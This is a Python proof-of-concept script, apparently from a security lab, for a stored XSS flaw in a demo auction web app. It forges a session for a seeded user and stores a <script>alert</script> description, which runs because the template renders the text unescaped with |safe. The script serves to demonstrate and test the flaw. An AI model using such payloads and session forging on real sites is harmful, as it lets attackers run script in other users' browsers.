"""PoC #2 - Stored XSS in the auction description (Branch_B).

The auction detail page renders the stored description as raw HTML (|safe),
so a <script> saved by one user runs in the browser of anyone who opens that
auction. This script stores a harmless demo payload as the seeded user
'giorgos' (id 15) and prints the auction URL to open in a browser.

Run it INSIDE the running web container so it writes to the same demo database:

    docker exec -i student-auctions-initial-web-1 \
        python - < pocs/auctions/poc2_xss_seed.py

Then open the printed URL in a browser:
    VULNERABLE -> a JavaScript alert box appears.
    SECURE     -> the text is shown escaped, no alert.

Reset: the script prints a DELETE line; or run `docker compose down -v`.
Local demo only, fictional data.
"""

from app import create_app

PAYLOAD = '<script>alert("XSS by giorgos")</script>'
ATTACKER_ID = 15  # seeded user 'giorgos'

app = create_app()
client = app.test_client()

with client.session_transaction() as s:
    s["user_id"] = ATTACKER_ID

response = client.post(
    "/auctions",
    data={
        "title": "XSS demo listing",
        "description": PAYLOAD,
        "starting_price": "5.00",
        "ends_at": "2030-01-01T10:00",
        "is_public": "1",
    },
    follow_redirects=False,
)

location = response.headers.get("Location", "")
auction_id = location.rstrip("/").split("/")[-1]

print("Stored payload as user", ATTACKER_ID)
print("Open this URL in a browser:")
print("    http://127.0.0.1:5000/auctions/%s" % auction_id)
print("Reset later with:")
print("    DELETE FROM auctions WHERE id = %s;" % auction_id)
